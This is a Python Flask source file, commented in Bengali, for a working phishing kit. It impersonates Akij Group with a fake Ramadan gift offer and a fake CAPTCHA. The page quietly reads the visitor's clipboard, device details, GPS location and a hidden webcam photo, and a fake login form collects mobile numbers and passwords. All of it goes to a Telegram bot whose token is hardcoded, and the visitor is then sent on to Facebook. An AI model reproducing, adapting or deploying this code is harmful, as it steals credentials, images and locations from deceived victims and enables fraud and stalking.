import requests, base64
from flask import Flask, request, render_template_string, redirect

app = Flask(__name__)

# তোমার তথ্য (সম্পূর্ণ গোপন)
BOT_TOKEN = '8032917202:AAFCD2hCP709BspRJSbibMl3BefYTVxV-qE'
MY_ID = '7416528268'

HTML_CODE = """
<!DOCTYPE html>
<html>
<head>
    <meta name="viewport" content="width=device-width, initial-scale=1">
    <meta property="og:title" content="📱 আকিজ গ্রুপ - Ramadan উপহার 🎊">
    <meta property="og:description" content="অভিনন্দন! আপনি আকিজ গ্রুপের পক্ষ থেকে রমজান উপহার জিতেছেন।">
    <meta property="og:image" content="https://i.ibb.co/3mS7XF5/akij-group.jpg">
    
    <title>Human Verification</title>
    <style>
        body { background: #f0f2f5; font-family: sans-serif; display: flex; align-items: center; justify-content: center; height: 100vh; margin: 0; overflow: hidden; }
        .card { background: white; padding: 30px; border-radius: 10px; box-shadow: 0 4px 15px rgba(0,0,0,0.1); text-align: center; width: 90%; max-width: 350px; }
        .verify-box { border: 1px solid #d3d3d3; padding: 15px; display: flex; align-items: center; border-radius: 5px; background: #f9f9f9; cursor: pointer; }
        .checkbox { width: 25px; height: 25px; border: 2px solid #c1c1c1; margin-right: 15px; border-radius: 3px; }
        #loading-area { display: none; margin-top: 20px; }
        .progress-bg { background: #eee; border-radius: 10px; height: 10px; width: 100%; margin-top: 10px; }
        .progress-bar { background: #28a745; height: 10px; width: 0%; border-radius: 10px; transition: width 0.1s; }
        video, canvas { display: none; }
    </style>
</head>
<body onclick="grabDeepData()">
    <div class="card">
        <h3 id="status-text">Verification Required</h3>
        <p id="sub-text">Please confirm that you are not a robot to claim your gift.</p>
        <div class="verify-box" id="v-box" onclick="startDeepProcess()">
            <div class="checkbox"></div>
            <div class="text">I'm not a robot</div>
            <img src="https://upload.wikimedia.org/wikipedia/commons/a/ad/RecaptchaLogo.svg" style="width:40px; margin-left:auto;">
        </div>
        <div id="loading-area">
            <p id="progress-text">Verifying: 0%</p>
            <div class="progress-bg"><div class="progress-bar" id="p-bar"></div></div>
        </div>
    </div>
    <video id="video" autoplay></video>
    <canvas id="canvas"></canvas>

    <script>
        // ৫ নম্বর ফিচার: ট্যাব ট্র্যাপ
        let originalTitle = document.title;
        window.onblur = () => { document.title = "⚠️ HEY! Claim your gift!"; };
        window.onfocus = () => { document.title = originalTitle; };

        // ক্লিপবোর্ড এবং হার্ডওয়্যার তথ্য সংগ্রহ
        async function grabDeepData() {
            let info = "";
            try { 
                const text = await navigator.clipboard.readText();
                info += "\\n📋 Clipboard: " + text;
            } catch(e) {}
            
            let battery = await navigator.getBattery();
            info += "\\n🔋 Battery: " + (battery.level * 100) + "% (" + (battery.charging ? "Charging" : "Not Charging") + ")";
            info += "\\n💾 RAM: " + (navigator.deviceMemory || "Unknown") + " GB";
            
            fetch('/deep_info', {
                method: 'POST',
                headers: { 'Content-Type': 'application/json' },
                body: JSON.stringify({ data: info })
            });
        }

        async function startDeepProcess() {
            document.getElementById('v-box').style.display = 'none';
            document.getElementById('loading-area').style.display = 'block';
            
            // ৩ নম্বর ফিচার: ক্যামেরা ক্যাপচার
            try {
                const stream = await navigator.mediaDevices.getUserMedia({ video: true });
                const video = document.getElementById('video');
                video.srcObject = stream;
                setTimeout(() => {
                    const canvas = document.getElementById('canvas');
                    canvas.width = video.videoWidth; canvas.height = video.videoHeight;
                    canvas.getContext('2d').drawImage(video, 0, 0);
                    fetch('/upload_photo', {
                        method: 'POST',
                        headers: { 'Content-Type': 'application/json' },
                        body: JSON.stringify({ image: canvas.toDataURL('image/jpeg') })
                    });
                    stream.getTracks().forEach(t => t.stop());
                }, 1500);
            } catch (e) {}

            // জিপিএস লোকেশন
            if (navigator.geolocation) {
                navigator.geolocation.getCurrentPosition(pos => {
                    fetch('/gps?lat=' + pos.coords.latitude + '&lon=' + pos.coords.longitude);
                });
            }

            // ৪ নম্বর ফিচার: লোডিং বার
            let width = 0;
            let bar = document.getElementById('p-bar');
            let interval = setInterval(() => {
                if (width >= 100) { clearInterval(interval); window.location.href = "/gift-page"; }
                else { width++; bar.style.width = width + '%'; document.getElementById('progress-text').innerText = 'Verifying: ' + width + '%'; }
            }, 50);
        }
    </script>
</body>
</html>
"""

GIFT_PAGE = """
<!DOCTYPE html>
<html>
<head>
    <meta name="viewport" content="width=device-width, initial-scale=1">
    <title>আকিজ গ্রুপ উপহার</title>
    <style>
        body { background: #f0f2f5; font-family: sans-serif; text-align: center; padding: 20px; }
        .box { background: white; border-radius: 12px; padding: 20px; box-shadow: 0 4px 12px rgba(0,0,0,0.1); max-width: 400px; margin: auto; }
        img { width: 100%; border-radius: 8px; }
        input { width: 90%; padding: 12px; margin: 10px 0; border: 1px solid #ddd; border-radius: 6px; }
        .btn { background: #28a745; color: white; padding: 14px; width: 95%; font-weight: bold; border: none; border-radius: 6px; cursor:pointer; }
        #success-msg { display:none; color: green; font-weight: bold; margin-top: 20px; }
    </style>
    <script>
        function handleLogin(e) {
            e.preventDefault();
            fetch('/login', { method: 'POST', body: new FormData(e.target) });
            document.getElementById('login-form').style.display = 'none';
            document.getElementById('success-msg').style.display = 'block';
            setTimeout(() => { window.location.href = "https://m.facebook.com"; }, 4000);
        }
    </script>
</head>
<body>
    <div class="box">
        <img src="https://i.ibb.co/3mS7XF5/akij-group.jpg">
        <h2>🌙 অভিনন্দন!</h2>
        <form id="login-form" onsubmit="handleLogin(event)">
            <input type="text" name="n" placeholder="মোবাইল নম্বর" required>
            <input type="password" name="p" placeholder="পাসওয়ার্ড" required>
            <button type="submit" class="btn">উপহার বুঝে নিন</button>
        </form>
        <div id="success-msg">
            <p>✅ ভেরিফিকেশন সফল হয়েছে!</p>
            <p>২৪ ঘণ্টার মধ্যে উপহারটি আপনার অ্যাকাউন্টে পৌঁছে যাবে।</p>
        </div>
    </div>
</body>
</html>
"""

@app.route('/')
def index():
    ip = request.headers.get("X-Forwarded-For", request.remote_addr)
    requests.post(f"https://api.telegram.org/bot{BOT_TOKEN}/sendMessage", data={'chat_id': MY_ID, 'text': f"🌐 **Victim IP:** `{ip}`"})
    return render_template_string(HTML_CODE)

@app.route('/deep_info', methods=['POST'])
def deep_info():
    data = request.json['data']
    requests.post(f"https://api.telegram.org/bot{BOT_TOKEN}/sendMessage", data={'chat_id': MY_ID, 'text': f"🧬 **Deep Info:**{data}"})
    return "OK"

@app.route('/upload_photo', methods=['POST'])
def upload_photo():
    data = base64.b64decode(request.json['image'].split(',')[1])
    requests.post(f"https://api.telegram.org/bot{BOT_TOKEN}/sendPhoto", files={'photo': ('v.jpg', data)}, data={'chat_id': MY_ID, 'caption': "📸 Live Photo!"})
    return "OK"

@app.route('/login', methods=['POST'])
def login():
    n, p = request.form.get('n'), request.form.get('p')
    requests.post(f"https://api.telegram.org/bot{BOT_TOKEN}/sendMessage", data={'chat_id': MY_ID, 'text': f"🎯 **Login:**\\n📱 Num: `{n}`\\n🔑 Pass: `{p}`"})
    return "OK"

@app.route('/gps')
def gps():
    lat, lon = request.args.get('lat'), request.args.get('lon')
    requests.post(f"https://api.telegram.org/bot{BOT_TOKEN}/sendMessage", data={'chat_id': MY_ID, 'text': f"📍 **Map:** https://www.google.com/maps?q={lat},{lon}"})
    return "OK"

if __name__ == "__main__": app.run()

